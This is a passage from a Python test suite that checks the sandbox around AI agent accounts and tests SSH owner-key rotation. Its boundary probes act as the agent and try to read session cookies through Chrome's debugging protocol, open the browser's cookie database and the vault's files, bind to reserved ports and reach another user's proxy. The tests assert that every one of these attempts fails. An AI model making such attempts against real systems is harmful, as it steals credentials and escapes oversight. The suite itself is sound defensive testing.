                assert any(t["targetId"] == value for t in cdp.call("Target.getTargets")["targetInfos"])
                session = cdp.call("Target.attachToTarget", {"targetId": value, "flatten": True})["sessionId"]
                nodes = cdp.call("Accessibility.getFullAXTree", {}, session)["nodes"]
                fields = [n for n in nodes if n.get("role", {}).get("value") == "textbox"
                          and n.get("name", {}).get("value") == "Verification"]
                assert len(fields) == 1 and fields[0]["value"]["value"] == "aok", "the viewer's change was lost"
                document = cdp.call("DOM.getDocument", {}, session)["root"]["nodeId"]
                button = cdp.call("DOM.querySelector", {"nodeId": document, "selector": "#finish"}, session)["nodeId"]
                assert button
                box = cdp.call("DOM.getBoxModel", {"nodeId": button}, session)["model"]["content"]
                point = {"x": sum(box[::2]) / 4, "y": sum(box[1::2]) / 4, "button": "left", "clickCount": 1}
                for event in ("mousePressed", "mouseReleased"):
                    cdp.call("Input.dispatchMouseEvent", dict(point, type=event), session)
            else:
                pages = [t for t in cdp.call("Target.getTargets")["targetInfos"] if t["url"].startswith(value + "/")]
                assert pages, "the signed site was absent"
                for page in pages:
                    session = cdp.call("Target.attachToTarget", {"targetId": page["targetId"], "flatten": True})["sessionId"]
                    blocked("Runtime.evaluate", session, {"expression": "document.cookie"})
        return
    if kind == "foreign":
        with socket.socket(socket.AF_UNIX) as sock:
            try:
                sock.connect("/run/fleet-browser/alpha/cdp.sock")
            except PermissionError as e:
                assert e.errno == errno.EACCES
                return
        raise AssertionError("an unrelated user reached the proxy")
    if kind in ("files", "private-file"):
        paths = (value, "/run/fleet-vault/signed/alpha") if kind == "files" else (value,)
        for path in paths:
            for mode in ("rb", "r+b"):
                try:
                    with open(path, mode):
                        pass
                except PermissionError as e:
                    assert e.errno == errno.EACCES
                else:
                    raise AssertionError(f"agent opened {path} in {mode}")
        return
    for family, host in ((socket.AF_INET, "127.0.0.1"), (socket.AF_INET6, "::1")):
        for port in tuple(int(word) for word in value.split()) or (9300, 5910):
            with socket.socket(family) as sock:
                sock.settimeout(3)
                try:
                    getattr(sock, kind)((host, port))
                except OSError as e:
                    assert e.errno in ({errno.EPERM, errno.EACCES} if kind == "bind" else {errno.EPERM, errno.ECONNREFUSED}), e
                else:
                    raise AssertionError(f"agent could {kind} port {port}")


def boundary_viewer(sock, password):
    """Authenticate as the viewer with x11vnc's own library, then type into the focused challenge field."""
    import ctypes
    import struct
    with sock.makefile("rb") as stream:
        assert stream.read(12) == b"RFB 003.008\n"
        sock.sendall(b"RFB 003.008\n")
        count = stream.read(1)[0]
        assert 2 in stream.read(count), "VNC password authentication was absent"
        sock.sendall(b"\x02")
        raw = stream.read(16)
        assert len(raw) == 16
        challenge = (ctypes.c_ubyte * 16).from_buffer_copy(raw)
        encrypt = ctypes.CDLL("libvncserver.so.1").rfbEncryptBytes
        encrypt.argtypes = [ctypes.POINTER(ctypes.c_ubyte), ctypes.c_char_p]
        encrypt.restype = None
        encrypt(challenge, password)
        sock.sendall(bytes(challenge))
        assert stream.read(4) == bytes(4), "the viewer did not authenticate"
        sock.sendall(b"\x01")  # shared ClientInit
        server = stream.read(24)
        assert len(server) == 24
        length = int.from_bytes(server[20:], "big")
        assert length < 65536 and len(stream.read(length)) == length
        for key in b"ok":
            for down in (1, 0):
                sock.sendall(struct.pack(">BB2xI", 4, down, key))


def boundary_inside():
    import ports
    import vault
    subprocess.run(["groupadd", "fleet-agents"], check=True)
    for name in ("fleet-alpha", "fleet-vault", "fleet-beta"):
        groups = [] if name == "fleet-vault" else ["-G", "fleet-agents"]
        subprocess.run(["useradd", "-m", "-U", "-K", "HOME_MODE=0700", *groups, name], check=True)

    # This container runs its services directly. Skip only the calls to the absent system manager.
    # Run the production provisioning code, including its private groups, home mode, and tmpfiles ACLs.
    run = subprocess.run
    def install_command(args, **opts):
        if tuple(args) == ("systemctl", "is-active", "--quiet", "fleet-browser@alpha.service"):
            return subprocess.CompletedProcess(args, 3)  # Chrome starts directly below.
        if tuple(args) in (("systemctl", "daemon-reload"), ("systemctl", "try-restart", "fleet-vault.service"),
                           ("systemctl", "--user", "--machine=fleet-alpha@.host", "stop", "fleet_browser.service", "fleet_vnc.service")):
            return subprocess.CompletedProcess(args, 0)
        return run(args, **opts)
    with patch.object(subprocess, "run", install_command):
        ports.browser_setup("fleet-alpha")
    agent, browser, broker, foreign = (pwd.getpwnam(name) for name in ("fleet-alpha", "fleet-browser-alpha", "fleet-vault", "fleet-beta"))
    agents_gid = grp.getgrnam("fleet-agents").gr_gid
    for folder, gid, mode in (("/run/fleet-vault", agents_gid, 0o750), ("/var/lib/fleet-vault", broker.pw_gid, 0o700)):
        os.makedirs(folder)
        os.chown(folder, broker.pw_uid, gid)
        os.chmod(folder, mode)
    Path("/etc/fleet-browser").mkdir()
    Path("/etc/fleet-browser/ports").write_text("fleet-alpha 9300 5910\nfleet-alpha step 9500\n")
    # All children inherit this disposable scope. The container has its own network and cgroup namespace.
    scope, pins = Path("/sys/fs/cgroup/r05-test"), Path("/run/r05-bpf")
    scope.mkdir()
    (scope / "cgroup.procs").write_text(str(os.getpid()))
    pins.mkdir()
    subprocess.run(["mount", "-t", "bpf", "bpf", str(pins)], check=True)
    rows = ports.browser_rows()
    assert rows == [(browser.pw_uid, 9300, 5910)]
    _, steps, kept = ports.browser_assignments("/etc/fleet-browser/ports")
    assert steps == {9500: agent.pw_uid}, steps
    # a real kernel loads the guard with a step port (its verifier takes the program), and holds it below
    ports.browser_guard(rows, scope=str(scope), pins=str(pins), steps=steps, kept=kept)

    def launch(user, args, wait=True, group=None, timeout=20, **options):
        command = [sys.executable] + list(args)
        ident = dict(user=user.pw_uid, group=user.pw_gid if group is None else group,
                     extra_groups=os.getgrouplist(user.pw_name, user.pw_gid), cwd=user.pw_dir,
                     env=dict(os.environ, HOME=user.pw_dir, USER=user.pw_name, LOGNAME=user.pw_name))
        if wait:
            return subprocess.run(command, check=True, timeout=timeout, **ident, **options)
        return subprocess.Popen(command, **ident, **options)

    from leftovers import TEST_DIR
    script = os.path.join(TEST_DIR, "test_server_access.py")
    def probe(kind, value="", user=agent):
        launch(user, [script, "boundary-probe", kind, value], timeout=75 if kind in ("signin", "clients") else 20)

    def line_from(process, timeout):
        data = bytearray()
        end = time.monotonic() + timeout
        while len(data) < 2048 and time.monotonic() < end:
            if not select.select([process.stdout], [], [], max(0, end - time.monotonic()))[0]:
                break
            part = os.read(process.stdout.fileno(), 1024)
            if not part:
                break
            data.extend(part)
            if data.endswith(b"\n"):
                return data.decode().rstrip("\n")
        raise AssertionError("the vault process did not return a complete answer in time")

    def start_broker(login):
        service = launch(broker, [script, "boundary-broker"], wait=False, group=agents_gid,
                         stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True)
        service.stdin.write(json.dumps(login) + "\n")
        service.stdin.flush()
        assert line_from(service, 10) == "ready"
        sock = Path("/run/fleet-vault/vault.sock").stat()
        assert (sock.st_uid, sock.st_gid, sock.st_mode & 0o777) == (broker.pw_uid, agents_gid, 0o660)
        return service

    def stop_broker(service):
        service.stdin.close()
        assert service.wait(timeout=10) == 0

    def listening(process, port):
        end = time.monotonic() + 20
        while vault.signin_listeners(port) != {browser.pw_uid}:
            assert process.poll() is None and time.monotonic() < end, f"browser service did not open port {port}"
            time.sleep(0.1)

    stage = "/run/fleet-browser/alpha/staging/example"
    launch(browser, ["-c", "import os, sys; part=sys.argv[1]+'.crdownload'; "
                           "fd=os.open(part, os.O_CREAT|os.O_EXCL|os.O_WRONLY, 0o600); "
                           "os.write(fd, b'ordinary download'); os.close(fd); os.rename(part, sys.argv[1])", stage])
    assert Path(stage).stat().st_mode & 0o777 == 0o600
    probe("private-file", stage)
    from leftovers import ROOT
    launch(browser, ["-I", os.path.join(ROOT, "ports.py"), "browser-downloads", "fleet-alpha"])
    launch(agent, ["-c", "from pathlib import Path; import sys; assert Path(sys.argv[1]).read_text() == 'ordinary download'", stage])
    probe("private-file", stage, user=foreign)
    probe("bind")  # both ports are vacant
    probe("bind", "9500", user=foreign)  # another agent binds no step port of fleet-alpha's (finding A)
    probe("bind", "9500", user=browser)  # nor does fleet-alpha's own browser account: a step is the agent's alone
    password = secrets.token_urlsafe(24)
    seed = base64.b32encode(os.urandom(16)).decode()
    accepted = []
    viewer_typed, resumed = threading.Event(), threading.Event()
    class Site(BaseHTTPRequestHandler):
        frame = None        # the address of the hand-off page's frame of another site

        def log_message(self, *_):
            pass

        def page(self, form=None):
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            if form is None:
                self.send_header("Set-Cookie", "r05_session=synthetic; HttpOnly; Max-Age=3600; Path=/")
            self.end_headers()
            self.wfile.write((form or '<form method="post" action="/save"><label>Note<input name="note"></label><button>Save</button></form>').encode())

        def do_GET(self):
            if self.path == "/handoff":
                self.page("""<form method="post" action="/finish">
                    <label>Verification<input id="challenge" name="challenge"
                      oninput="if (this.value === 'aok') fetch('/viewer-ready')"></label>
                    <button id="finish">Continue</button></form><iframe src="%s"></iframe>""" % self.frame)
            elif self.path == "/frame":
                self.page("<p>Frame</p>")
            elif self.path == "/framed":          # this site under its other loopback name: a frame of another site
                self.page(f'<iframe src="http://localhost:{self.server.server_port}/frame"></iframe>')
            elif self.path == "/edit":
                if self.headers.get("Cookie") != "r05_session=synthetic":
                    return self.send_error(403)
                self.page('<form method="post" action="/save"><label>Note<input name="note"></label><button>Save</button></form>')
            elif self.path == "/viewer-ready":
                viewer_typed.set()
                self.page("Ready")
            else:
                self.page('<form method="post" action="/challenge"><input type="password" name="password"><button>Go</button></form>')

        def do_POST(self):
            data = urllib.parse.parse_qs(self.rfile.read(int(self.headers["Content-Length"])).decode())
            if self.path == "/challenge" and data.get("password") == [password]:
                accepted.append("password")
                self.page('<form method="post" action="/done"><input name="otp" autocomplete="one-time-code"><button>Go</button></form>')
            elif self.path == "/done" and data.get("otp") in ([vault.totp_now(seed, time.time() + d)] for d in (-30, 0)):
                accepted.append("otp")
                self.page()
            elif (self.path == "/save" and self.headers.get("Cookie") == "r05_session=synthetic"
                  and data.get("note") in (["signed action"], ["signed Playwright action"])):
                accepted.append(data["note"][0])
                self.page("Saved")
            elif self.path == "/finish" and data.get("challenge") == ["aok"]:
                resumed.set()
                self.page("Complete")
            else:
                self.send_error(403)

    with ThreadingHTTPServer(("127.0.0.1", 0), Site) as site:
        threading.Thread(target=site.serve_forever, daemon=True).start()
        url = f"http://127.0.0.1:{site.server_port}/login"
        chrome = launch(browser, ["-c", "import fleet; fleet.BROWSER_CHROME='/usr/bin/chromium'; fleet.cmd_browser_run(None)"],
                        wait=False)
        listening(chrome, 9300)
        login = {"url": url, "username": "example", "password": password, "totp": seed}
        service = start_broker(login)
        probe("foreign", user=foreign)
        probe("clients", url)
        handoff = f"http://localhost:{site.server_port}/handoff"
        other_site = ThreadingHTTPServer(("127.0.0.1", 0), Site)
        threading.Thread(target=other_site.serve_forever, daemon=True).start()
        other = f"http://localhost:{other_site.server_port}/note"
        Site.frame = f"http://127.0.0.1:{other_site.server_port}/frame"
        framed = f"http://127.0.0.1:{other_site.server_port}/framed"
        held = launch(agent, [script, "boundary-probe", "hold", f"{handoff} {other} {framed}"], wait=False,
                      stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True)
        old_target, scripted_target, framing_target = line_from(held, 15).split()
        password_command = "from argparse import Namespace; import fleet; fleet.cmd_browser_control(Namespace(action='vnc-password'))"
        viewer_password = launch(browser, ["-c", password_command], stdout=subprocess.PIPE).stdout.strip()
        vnc = launch(browser, ["-c", "import fleet; fleet.cmd_vnc_run(None)"], wait=False)
        listening(vnc, 5910)
        assert (Path(browser.pw_dir).stat().st_mode & 0o777) == 0o700
        probe("connect")  # a real browser and VNC server now own both ports
        probe("connect", user=browser)
        held.stdin.write("check\n")
        held.stdin.close()
        assert held.wait(timeout=10) == 0
        with vault.SigninCdp(9300, browser.pw_uid) as cdp:
            end = time.monotonic() + 5
            while True:
                tabs = cdp.call("Target.getTargets")["targetInfos"]
                assert old_target in {t["targetId"] for t in tabs}
                clean = [t for t in tabs if t.get("type") == "page" and t.get("url") == handoff]
                if clean:
                    page, = clean
                    assert page["targetId"] == old_target
                    break
                assert time.monotonic() < end, "the viewer's original tab is missing"
                time.sleep(0.1)
            assert page.get("browserContextId") not in cdp.call("Target.getBrowserContexts")["browserContextIds"]
            session = cdp.call("Target.attachToTarget", {"targetId": page["targetId"], "flatten": True})["sessionId"]
            assert cdp.call("Runtime.evaluate", {"expression": "document.visibilityState==='visible' && "
                                                "document.activeElement?.id==='challenge' && document.activeElement.value==='a'"}, session)["result"]["value"] is True
            # the tab that the agent's script reached stays, on its address, with a new document and no marker
            again, = [t for t in cdp.call("Target.getTargets")["targetInfos"] if t["targetId"] == scripted_target]
            assert again["url"] == other, again
            session = cdp.call("Target.attachToTarget", {"targetId": scripted_target, "flatten": True})["sessionId"]
            time.sleep(0.2)     # eight ticks of the old document's timer, if it still ran
            assert cdp.call("Runtime.evaluate", {"expression": "document.readyState!=='loading' && "
                                                "document.documentElement.dataset.r05===undefined"}, session)["result"]["value"] is True
            # so is the tab whose frame of another site the agent's script reached, and that frame with it; the frame
            # of another site in the owner's tab is the one that the agent tries after the take-over
            again, = [t for t in cdp.call("Target.getTargets")["targetInfos"] if t["targetId"] == framing_target]
            assert again["url"] == framed, again
            end = time.monotonic() + 5
            while True:
                frames = [t for t in cdp.call("Target.getTargets")["targetInfos"] if t.get("type") == "iframe"]
                inner = [t["targetId"] for t in frames if t["url"] == f"http://localhost:{other_site.server_port}/frame"]
                shown = [t["targetId"] for t in frames if t["url"] == Site.frame]
                if len(inner) == len(shown) == 1:
                    break
                assert time.monotonic() < end, f"the frames of other sites are missing: {frames}"
                time.sleep(0.1)
            session = cdp.call("Target.attachToTarget", {"targetId": inner[0], "flatten": True})["sessionId"]
            time.sleep(0.2)
            assert cdp.call("Runtime.evaluate", {"expression": "document.readyState!=='loading' && "
                                                "document.documentElement.dataset.r05===undefined"}, session)["result"]["value"] is True
        with socket.create_connection(("127.0.0.1", 5910), 5) as viewer:
            boundary_viewer(viewer, viewer_password)
            assert viewer_typed.wait(5), "the viewer's input did not reach the foreground tab"
        assert vnc.wait(timeout=10) == 0  # x11vnc -once ends after the authenticated viewer disconnects.
        probe("resume", f"{old_target} {shown[0]}")
        assert resumed.wait(5), "the agent could not submit the viewer's answer on the original tab"
        assert accepted == ["password", "otp", "signed action", "signed Playwright action"]
        signed = Path("/run/fleet-vault/signed/alpha")
        assert signed.stat().st_uid == broker.pw_uid and signed.stat().st_mode & 0o777 == 0o600
        assert url.removesuffix("/login") in json.loads(signed.read_text())
        probe("signed", url.removesuffix("/login"))
        stop_broker(service)
        # Reboot discards the tmpfs state. The new broker must restore it before the first script on the signed site.
        signed.unlink()
        service = start_broker(login)
        probe("signed", url.removesuffix("/login"))
        assert signed.stat().st_uid == broker.pw_uid and signed.stat().st_mode & 0o777 == 0o600
        assert url.removesuffix("/login") in json.loads(signed.read_text())
        stop_broker(service)
        # A normal Chrome exit commits queued cookie writes before we open the actual database.
        with vault.SigninCdp(9300, browser.pw_uid) as cdp:
            cdp.send({"id": 1, "method": "Browser.close"})
        assert chrome.wait(timeout=20) == 0
        cookies = next(path for path in (Path(browser.pw_dir) / ".fleet/browser/Default").rglob("Cookies") if path.is_file())
        assert cookies.stat().st_uid == browser.pw_uid
        with contextlib.closing(sqlite3.connect(cookies.as_uri() + "?mode=ro", uri=True)) as db:
            assert db.execute("SELECT COUNT(*) FROM cookies WHERE name='r05_session'").fetchone()[0] == 1
        probe("files", str(cookies))
        site.shutdown()
        other_site.shutdown()
        other_site.server_close()


class OwnerAccessRotation(unittest.TestCase):
    """R01b: the program that the Mac sends to each Linux server to rotate the owner access key
    (OwnerAccess.remoteRotateScript in app/Sources/FleetCore/OwnerAccessKey.swift, read from that file, so this is the
    program that the app sends), over a real sshd with the app's own SSH rules (one key alone, no configuration file,
    the strict host key rule): phase 1 appends the new key's line over the old key, phase 2a logs in with the new key
    alone, phase 2b retires the old key on the server and takes its line out; then the old key is refused and the new
    one taken, a way back to the old key is refused, and every other line stays. A clone of the published repository
    has no app/, so there it skips (test_publish)."""

    SWIFT = os.path.join(leftovers.ROOT, "app", "Sources", "FleetCore", "OwnerAccessKey.swift")
    HEAD = 'static let remoteRotateScript = #"""\n'

    def setUp(self):
        if not os.path.isfile(self.SWIFT):
            self.skipTest("the apps' folder app/ is not in this tree (the published repository has none)")

    @classmethod
    def program(cls):
        text = Path(cls.SWIFT).read_text(encoding="utf-8")
        start = text.index(cls.HEAD) + len(cls.HEAD)
        return text[start:text.index('\n"""#', start)]

    @staticmethod
    def key(folder, name):
        """A new Ed25519 key of the comment that the app gives its access key: its file, its public line, its
        fingerprint as ssh-keygen -l prints it."""
        path = os.path.join(folder, name)
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "founderizer-owner-access", "-f", path],
                       check=True)
        line = Path(path + ".pub").read_text(encoding="utf-8").strip()
        digest = hashlib.sha256(base64.b64decode(line.split()[1])).digest()
        return path, line, "SHA256:" + base64.b64encode(digest).decode().rstrip("=")

    def test_the_program_reads_as_the_python_of_ubuntu_22_04(self):
        """The servers' oldest Python is 3.10 (Ubuntu 22.04), and the program runs there from its standard input. Bug: a
        newer form in the program (a `match`, an `except*`) stops every rotation on such a server."""
        import ast
        ast.parse(self.program(), feature_version=(3, 10))

    def test_a_list_that_names_the_old_key_gets_no_new_line(self):
        """A key that the server's list names opens nothing there, so a rotation from it proves nothing: phase 1 adds no
        line, and leaves both files as they were. A line that is there already goes on. A call that does not name the
        old key writes nothing."""
        if not shutil.which("ssh-keygen"):
            self.skipTest("this machine has no ssh-keygen")
        folder = tempfile.mkdtemp(prefix="test-owner-access-")
        self.addCleanup(shutil.rmtree, folder, True)
        _, old_line, old_print = self.key(folder, "old")
        _, new_line, new_print = self.key(folder, "new")
        listed, held, both = old_print + "\n", old_line + "\n", old_line + "\n" + new_line + "\n"
        cases = [("a list that names it", listed, held, [old_print], None, "refused_old_key_is_retired"),
                 ("the same, with no line at all", listed, "", [old_print], None, "refused_old_key_is_retired"),
                 ("the new line is there", listed, both, [old_print], both, ""),
                 ("a list of another key", "SHA256:another\n", held, [old_print], both, ""),
                 ("no word of the old key", "", held, [], None, "refused_arguments")]
        for number, (what, names, before, retire, after, said) in enumerate(cases):
            with self.subTest(what):
                keys_dir = Path(folder, str(number), ".ssh")
                keys_dir.mkdir(mode=0o700, parents=True)
                os.chmod(keys_dir.parent, 0o700)
                keys, ledger = keys_dir / "authorized_keys", keys_dir / ".founderizer-retired-keys"
                keys.write_text(before)
                ledger.write_text(names)
                ran = subprocess.run([sys.executable, "-I", "-", "append", str(keys_dir), new_line, *retire],
                                     input=self.program(), capture_output=True, text=True, timeout=60)
                self.assertEqual(ran.returncode == 0, after is not None, ran.stderr)
                self.assertEqual(f"founderizer-rotate-appended:{new_print}" in ran.stdout, after is not None)
                self.assertIn(said, ran.stderr)
                self.assertEqual(keys.read_text(), before if after is None else after)
                self.assertEqual(ledger.read_text(), names)

    def test_a_rotation_over_sshd_retires_the_old_key_and_keeps_every_other_line(self):
        sshd, ssh = shutil.which("sshd") or "/usr/sbin/sshd", shutil.which("ssh")
        if sys.platform != "linux" or not os.path.isfile(sshd) or not ssh or not shutil.which("ssh-keygen"):
            self.skipTest("this machine has no sshd, ssh or ssh-keygen: the rotation over SSH runs on the test server")
        python = "/usr/bin/python3" if os.path.isfile("/usr/bin/python3") else sys.executable
        script = self.program().encode()
        folder = tempfile.mkdtemp(prefix="test-owner-access-")
        self.addCleanup(shutil.rmtree, folder, True)
        os.chmod(folder, 0o700)
        old_file, old_line, old_print = self.key(folder, "old")
        new_file, new_line, new_print = self.key(folder, "new")
        _, other_line, _ = self.key(folder, "other")
        other_line = other_line.replace("founderizer-owner-access", "founderizer@Studio")
        keys_dir = os.path.join(folder, "root", ".ssh")
        os.makedirs(keys_dir, mode=0o700)
        os.chmod(os.path.dirname(keys_dir), 0o700)        # the program refuses a parent that others may write
        keys = os.path.join(keys_dir, "authorized_keys")
        Path(keys).write_text(other_line + "\n" + old_line + "\n", encoding="utf-8")
        host_key = os.path.join(folder, "host")
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", host_key], check=True)
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            port = s.getsockname()[1]
        known = os.path.join(folder, "known_hosts")
        Path(known).write_text(f"[127.0.0.1]:{port} {Path(host_key + '.pub').read_text().strip()}\n")
        me = pwd.getpwuid(os.getuid()).pw_name
        config = os.path.join(folder, "sshd_config")
        # StrictModes no: the test's folders are under a /tmp that every user may write, which sshd would refuse
        Path(config).write_text(
            f"Port {port}\nListenAddress 127.0.0.1\nHostKey {host_key}\nPidFile {folder}/sshd.pid\n"
            f"AuthorizedKeysFile {keys}\nPubkeyAuthentication yes\nPasswordAuthentication no\n"
            f"KbdInteractiveAuthentication no\nUsePAM no\nStrictModes no\nAllowUsers {me}\n")
        if os.geteuid() == 0 and not os.path.isdir("/run/sshd"):     # sshd as root needs its privilege separation folder
            os.makedirs("/run/sshd", mode=0o755)
            self.addCleanup(shutil.rmtree, "/run/sshd", True)
        daemon = subprocess.Popen([sshd, "-D", "-e", "-f", config], stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)

        def stop():
            daemon.terminate()
            try:
                daemon.wait(timeout=5)
            except subprocess.TimeoutExpired:
                daemon.kill()
                daemon.wait(timeout=5)
            daemon.stderr.close()
        self.addCleanup(stop)
        deadline = time.monotonic() + 10
        while time.monotonic() < deadline and daemon.poll() is None:
            with socket.socket() as probe:
                if probe.connect_ex(("127.0.0.1", port)) == 0:
                    break
            time.sleep(0.05)
        else:
            daemon.kill()
            daemon.wait(timeout=5)
            self.skipTest("sshd did not start here: " + daemon.stderr.read().decode(errors="replace")[-400:])

        def login(key_file, command, stdin=b""):
            """One call in the app's own form (`HubRootRoute.arguments`): this key alone, no configuration file, no
            question, the strict host key rule."""
            return subprocess.run([ssh, "-F", "/dev/null", "-o", "IdentitiesOnly=yes", "-o", "BatchMode=yes",
                                   "-o", "StrictHostKeyChecking=yes", "-o", f"UserKnownHostsFile={known}",
                                   "-o", "ConnectTimeout=10", "-i", key_file, "-p", str(port), f"{me}@127.0.0.1",
                                   command], input=stdin, capture_output=True, timeout=60)

        def step(key_file, mode, line, *retire):
            command = " ".join([python, "-I", "-"] + [shlex.quote(a) for a in (mode, keys_dir, line) + retire])
            return login(key_file, command, script)

        appended = step(old_file, "append", new_line, old_print)                            # phase 1
        self.assertEqual(appended.returncode, 0, appended.stderr)
        self.assertIn(f"founderizer-rotate-appended:{new_print}", appended.stdout.decode())
        checked = login(new_file, "echo founderizer-root=$(id -u)")                         # phase 2a
        self.assertEqual(checked.returncode, 0, checked.stderr)
        self.assertIn(f"founderizer-root={os.getuid()}", checked.stdout.decode().split())
        pruned = step(new_file, "prune", new_line, old_print)                               # phase 2b
        self.assertEqual(pruned.returncode, 0, pruned.stderr)
        self.assertIn(f"founderizer-rotate-pruned:{new_print}", pruned.stdout.decode())

        self.assertEqual(login(old_file, "true").returncode, 255, "the old key still logs in")
        self.assertEqual(login(new_file, "true").returncode, 0)
        self.assertEqual(Path(keys).read_text(), other_line + "\n" + new_line + "\n")
        self.assertEqual(stat.S_IMODE(os.lstat(keys).st_mode), 0o600)
        self.assertEqual(Path(keys_dir, ".founderizer-retired-keys").read_text(), old_print + "\n")
        back = step(new_file, "append", old_line, new_print)                                # the way back
        self.assertEqual(back.returncode, 12)
        self.assertIn(f"retired_key_refused:{old_print}", back.stdout.decode())
        self.assertEqual(Path(keys).read_text(), other_line + "\n" + new_line + "\n")
        self.assertEqual(login(old_file, "true").returncode, 255)


if __name__ == "__main__":
    if os.environ.get("FLEET_R05_INSIDE") == "1" and sys.platform == "linux" and os.path.isfile("/.dockerenv"):
        if sys.argv[1:] == ["browser-boundary"]:
            boundary_inside()
        elif sys.argv[1:] == ["boundary-broker"]:
            boundary_broker()
        elif len(sys.argv) == 4 and sys.argv[1] == "boundary-probe":
            boundary_probe(sys.argv[2], sys.argv[3])
        else:
            unittest.main()
    else:
        unittest.main()
